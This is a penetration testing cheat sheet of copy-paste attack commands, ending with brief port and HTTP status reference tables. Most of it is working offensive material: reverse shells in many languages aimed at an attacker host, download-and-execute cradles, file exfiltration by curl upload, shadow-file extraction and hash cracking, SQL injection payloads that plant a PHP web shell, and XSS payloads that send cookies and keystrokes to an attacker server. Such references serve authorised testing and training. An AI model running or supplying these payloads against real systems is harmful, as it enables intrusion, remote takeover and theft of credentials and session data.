# Penetration Testing Cheat Sheet

> Copy-paste ready commands for common penetration testing operations. Organized by category for quick reference during engagements.

---

## Reverse Shells

### Bash
```bash
bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1
```

### Python
```bash
# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER_IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'

# Python 3 (one-liner)
export RHOST="<ATTACKER_IP>";export RPORT=<PORT>;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
```

### Perl
```bash
perl -e 'use Socket;$i="<ATTACKER_IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### PHP
```bash
php -r '$sock=fsockopen("<ATTACKER_IP>",<PORT>);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### Netcat
```bash
# Traditional netcat
nc -e /bin/bash <ATTACKER_IP> <PORT>

# Netcat without -e (use mkfifo)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <ATTACKER_IP> <PORT> > /tmp/f
```

### PowerShell
```powershell
# PowerShell reverse shell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<ATTACKER_IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### Ruby
```bash
ruby -rsocket -e 'f=TCPSocket.open("<ATTACKER_IP>",<PORT>).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### Java
```java
Runtime rt = Runtime.getRuntime();
String[] cmd = {"/bin/bash","-c","bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1"};
rt.exec(cmd);
```

### xterm
```bash
xterm -display <ATTACKER_IP>:1
# Attacker: Xnest :1
# Add allowed client: xhost +target_ip
```

### Socat
```bash
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER_IP>:<PORT>

# Attacker:
socat file:`tty`,raw,echo=0 TCP-L:<PORT>
```

---

## Shell Stabilization

```bash
# Python pty upgrade
python3 -c 'import pty; pty.spawn("/bin/bash")'
# OR
python -c 'import pty; pty.spawn("/bin/bash")'

# Then:
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows <num> cols <num>

# Or using script
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm

# Or using socat (requires socat on target)
# Attacker:
socat file:`tty`,raw,echo=0 TCP-L:<PORT>
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER_IP>:<PORT>
```

---

## File Transfer Methods

### wget
```bash
# Download file from attacker
wget http://<ATTACKER_IP>:<PORT>/file -O /tmp/file

# Download and execute
wget http://<ATTACKER_IP>:<PORT>/script.sh -O /tmp/script.sh && chmod +x /tmp/script.sh && /tmp/script.sh
```

### curl
```bash
# Download file
curl http://<ATTACKER_IP>:<PORT>/file -o /tmp/file

# Upload file
curl -X POST -F "file=@/local/file" http://<ATTACKER_IP>:<PORT>/upload

# Download and pipe to bash
curl http://<ATTACKER_IP>:<PORT>/script.sh | bash
```

### Python HTTP Server
```bash
# Start server on attacker
python3 -m http.server <PORT>

# Start server with upload capability
python3 -c 'import http.server; import socketserver; import cgi; class H(http.server.SimpleHTTPRequestHandler): def do_POST(self): form = cgi.FieldStorage(fp=self.rfile, headers=self.headers, environ={"REQUEST_METHOD":"POST"}); f = form["file"]; open(f.filename, "wb").write(f.file.read()); self.send_response(200); self.end_headers(); socketserver.TCPServer(("",<PORT>),H).serve_forever()'
```

### Netcat (nc)
```bash
# Receiver (target):
nc -lvp <PORT> > received_file
# Sender (attacker):
nc <TARGET_IP> <PORT> < file_to_send

# Or with timing:
# Attacker (send):
nc -q 0 <TARGET_IP> <PORT> < file_to_send
# Target (receive):
nc -lvnp <PORT> > received_file
```

### SMB (Windows)
```cmd
:: On attacker — start SMB server
impacket-smbserver share . -smb2support

:: On target — copy file
copy \\<ATTACKER_IP>\share\file.exe C:\temp\file.exe

:: Or map drive
net use Z: \\<ATTACKER_IP>\share
copy Z:\file.exe C:\temp\file.exe
net use Z: /delete
```

### certutil (Windows)
```cmd
certutil -urlcache -split -f http://<ATTACKER_IP>:<PORT>/file.exe C:\temp\file.exe
certutil -urlcache -split -f http://<ATTACKER_IP>:<PORT>/file.exe delete
```

### PowerShell
```powershell
# Download file
Invoke-WebRequest -Uri "http://<ATTACKER_IP>/file.exe" -OutFile "C:\temp\file.exe"

# Download and execute (cradle)
IEX(New-Object Net.WebClient).DownloadString("http://<ATTACKER_IP>/script.ps1")

# Download with proxy
Invoke-WebRequest -Uri "http://<ATTACKER_IP>/file" -OutFile "file" -Proxy "http://proxy:8080"
```

### Base64 Transfer (when binary transfer fails)
```bash
# On attacker — encode file
base64 file > file.b64

# On target — decode
echo "<base64_content>" | base64 -d > file

# For binary files
base64 -w0 file  # -w0 disables line wrapping
```

---

## Port Forwarding & Tunneling

### SSH Local Port Forward
```bash
# Forward local port to remote service through SSH
ssh -L <LOCAL_PORT>:<DESTINATION_IP>:<DESTINATION_PORT> <USER>@<SSH_SERVER>

# Example: Access internal web server
ssh -L 8080:192.168.1.100:80 user@pivot_host
# Now browse: http://localhost:8080
```

### SSH Remote Port Forward
```bash
# Expose a local service to the remote side
ssh -R <REMOTE_PORT>:<LOCAL_IP>:<LOCAL_PORT> <USER>@<SSH_SERVER>

# Example: Expose attacker's service to target's localhost
ssh -R 9999:127.0.0.1:4444 user@target
```

### SSH Dynamic Port Forward (SOCKS Proxy)
```bash
ssh -D <LOCAL_PORT> <USER>@<SSH_SERVER>

# Example:
ssh -D 9050 user@pivot_host

# Then use with proxychains
echo "socks5 127.0.0.1 9050" >> /etc/proxychains4.conf
proxychains nmap -sT -Pn <internal_target>
```

### Chisel
```bash
# Attacker (server):
chisel server --reverse -p 8000

# Target (client):
chisel client <ATTACKER_IP>:8000 R:8888:<INTERNAL_IP>:80
# Forwards target's internal_ip:80 to attacker's localhost:8888

# SOCKS proxy through chisel:
# Target:
chisel client <ATTACKER_IP>:8000 R:socks
# Creates SOCKS proxy on attacker at 1080

# Reverse SOCKS:
# Attacker:
chisel server --reverse -p 8000
# Target:
chisel client <ATTACKER_IP>:8000 R:socks
```

### Ligolo-ng
```bash
# Attacker (proxy):
./proxy -selfcert

# Target (agent):
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# In ligolo-ng console:
session                           # Select agent
ifconfig                          # View interfaces
start                             # Start tunnel
listener_add --addr 0.0.0.0:8888 --to 127.0.0.1:80  # Port forward
```

---

## Encoding / Decoding

### Base64
```bash
# Encode
echo -n "payload" | base64
echo -n "hello" | base64    # aGVsbG8=

# Decode
echo "aGVsbG8=" | base64 -d
# hello

# File encoding
base64 -w0 file.txt          # Encode file (-w0: no line wrapping)
base64 -d file.b64 > file    # Decode file
```

### URL Encoding
```bash
# Encode
python3 -c "import urllib.parse; print(urllib.parse.quote('<script>alert(1)</script>'))"
# %3Cscript%3Ealert%281%29%3C%2Fscript%3E

# Decode
python3 -c "import urllib.parse; print(urllib.parse.unquote('%3Cscript%3Ealert%281%29%3C%2Fscript%3E'))"

# Double URL encoding
python3 -c "import urllib.parse; s='%3Cscript%3E'; print(urllib.parse.quote(urllib.parse.quote(s)))"
```

### Hex Encoding
```bash
# String to hex
echo -n "hello" | xxd -p
# 68656c6c6f

# Hex to string
echo "68656c6c6f" | xxd -r -p
# hello

# With spaces
echo -n "hello" | xxd -p | sed 's/../\\x&/g'
# \x68\x65\x6c\x6c\x6f
```

### HTML Entity Encoding
```bash
# Encode
python3 -c "import html; print(html.escape('<script>alert(1)</script>'))"
# &lt;script&gt;alert(1)&lt;/script&gt;
```

---

## Password Cracking

### Hashcat
```bash
# Common hash types (-m):
# 0     = MD5
# 100   = SHA1
# 1400  = SHA256
# 1800  = SHA-512 (Unix)
# 500   = MD5-crypt (Unix $1$)
# 3200  = bcrypt ($2a$)
# 1000  = NTLM
# 13100 = Kerberos TGS
# 18200 = Kerberos AS-REP

# Basic cracking
hashcat -m <hash_type> hashes.txt /usr/share/wordlists/rockyou.txt

# With rules
hashcat -m <hash_type> hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Benchmark
hashcat -b -m <hash_type>

# Show cracked hashes
hashcat -m <hash_type> hashes.txt --show

# Attack modes:
# -a 0 = Dictionary attack
# -a 1 = Combinator attack
# -a 3 = Mask attack (brute force)
# -a 6 = Hybrid (wordlist + mask)
# -a 7 = Hybrid (mask + wordlist)

# Mask attack examples:
hashcat -m 0 -a 3 hashes.txt ?d?d?d?d?d?d          # 6-digit PIN
hashcat -m 0 -a 3 hashes.txt ?u?l?l?l?l?d?d?d?d     # Ulldddd pattern
hashcat -m 0 -a 3 hashes.txt ?a?a?a?a?a?a?a?a        # 8 chars brute force

# Mask character sets:
# ?l = abcdefghijklmnopqrstuvwxyz
# ?u = ABCDEFGHIJKLMNOPQRSTUVWXYZ
# ?d = 0123456789
# ?s = !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
# ?a = ?l?u?d?s
```

### John the Ripper
```bash
# Basic cracking
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Specify format
john --format=raw-sha256 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Common formats:
# raw-md5, raw-sha1, raw-sha256, raw-sha512
# bcrypt, sha512crypt, md5crypt
# netntlm, krb5tgs

# Show cracked passwords
john --show hashes.txt

# Incremental mode (brute force)
john --incremental hashes.txt

# Extract hashes from files
unshadow /etc/passwd /etc/shadow > unshadowed.txt
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt
```

---

## Common Nmap Commands

```bash
# Quick scan — top ports
nmap -sC -sV -oA scan <target>

# Full port scan
nmap -p- -sV --min-rate 1000 <target>

# UDP scan
nmap -sU --top-ports 20 <target>

# Aggressive scan
nmap -A -p- <target>

# Script scan
nmap --script=vuln <target>
nmap --script=smb-vuln* -p 445 <target>
nmap --script=http-enum -p 80,443 <target>
nmap --script=ssl-enum-ciphers -p 443 <target>

# Firewall evasion
nmap -f <target>                    # Fragment packets
nmap -D RND:10 <target>             # Decoys
nmap -S <spoof_ip> <target>         # Spoof source
nmap --source-port 53 <target>      # Use common source port
nmap --data-length 32 <target>      # Add random data

# Output formats
nmap -oN output.txt <target>        # Normal
nmap -oX output.xml <target>        # XML
nmap -oG output.gnmap <target>      # Grepable
nmap -oA output <target>            # All formats

# Scan from a list of targets
nmap -iL targets.txt -sC -sV
```

---

## SQL Injection Payloads

### Authentication Bypass
```sql
admin' OR '1'='1
admin' OR '1'='1'-- -
admin' OR '1'='1' #
admin'--
' OR 1=1-- -
' OR '1'='1'-- -
" OR 1=1-- -
' OR 1=1#
admin') OR ('1'='1'-- -
```

### Union-Based Extraction
```sql
-- Determine columns
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -

-- Union select
' UNION SELECT 1,2,3-- -

-- Extract data (MySQL)
' UNION SELECT table_name,2,3 FROM information_schema.tables-- -
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT username,password,3 FROM users-- -
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -
' UNION SELECT '<?php system($_GET["cmd"]);?>',2,3 INTO OUTFILE '/var/www/html/shell.php'-- -
```

### Blind SQL Injection
```sql
-- Boolean-based
' AND 1=1-- -    (True)
' AND 1=2-- -    (False)
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'-- -

-- Time-based
' AND SLEEP(5)-- -                                      (MySQL)
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -           (MySQL)
' WAITFOR DELAY '0:0:5'-- -                             (MSSQL)
' AND (SELECT 1 FROM pg_sleep(5))-- -                   (PostgreSQL)
```

---

## XSS Payloads

### Basic Payloads
```html
<script>alert('XSS')</script>
<script>alert(document.cookie)</script>
<script>alert(document.domain)</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<details open ontoggle=alert('XSS')>
<marquee onstart=alert('XSS')>
```

### Filter Bypass
```html
<ScRiPt>alert('XSS')</ScRiPt>
<script>al&#101;rt('XSS')</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<svg/onload=alert('XSS')>
<img/src=x/onerror=alert('XSS')>
<svg><script>alert&#40;1&#41;</script>
<script>\u0061lert('XSS')</script>
```

### Cookie Stealing
```html
<script>new Image().src='http://attacker/steal?c='+document.cookie</script>
<script>fetch('http://attacker/steal?c='+document.cookie)</script>
<script>document.location='http://attacker/steal?c='+document.cookie</script>
```

### Keylogger
```html
<script>document.onkeypress=function(e){fetch('http://attacker/log?key='+e.key)}</script>
```

### CSP Bypass
```html
<script>fetch('http://attacker/steal?d='+document.body.innerHTML)</script>
<link rel="stylesheet" href="http://attacker/css">
<base href="http://attacker/">
```

---

## Quick Reference — Common Ports

| Port | Service | Port | Service |
|------|---------|------|---------|
| 21 | FTP | 3306 | MySQL |
| 22 | SSH | 3389 | RDP |
| 23 | Telnet | 5432 | PostgreSQL |
| 25 | SMTP | 5900 | VNC |
| 53 | DNS | 6379 | Redis |
| 80 | HTTP | 8080 | HTTP Proxy |
| 110 | POP3 | 8443 | HTTPS Alt |
| 139 | NetBIOS | 9200 | Elasticsearch |
| 143 | IMAP | 11211 | Memcached |
| 443 | HTTPS | 27017 | MongoDB |
| 445 | SMB | 50000 | SAP |
| 1433 | MSSQL | 55555 | Custom |

---

## Quick Reference — HTTP Status Codes

| Code | Meaning | Relevance |
|------|---------|-----------|
| 200 | OK | Request succeeded |
| 301 | Moved Permanently | Redirect (follow it) |
| 302 | Found | Redirect (common after login) |
| 400 | Bad Request | Malformed request |
| 401 | Unauthorized | Authentication required |
| 403 | Forbidden | Authenticated but not authorized |
| 404 | Not Found | Resource doesn't exist |
| 405 | Method Not Allowed | Try different HTTP method |
| 500 | Internal Server Error | May reveal stack traces |
| 502 | Bad Gateway | Proxy/gateway issue |
| 503 | Service Unavailable | Server overloaded or in maintenance |
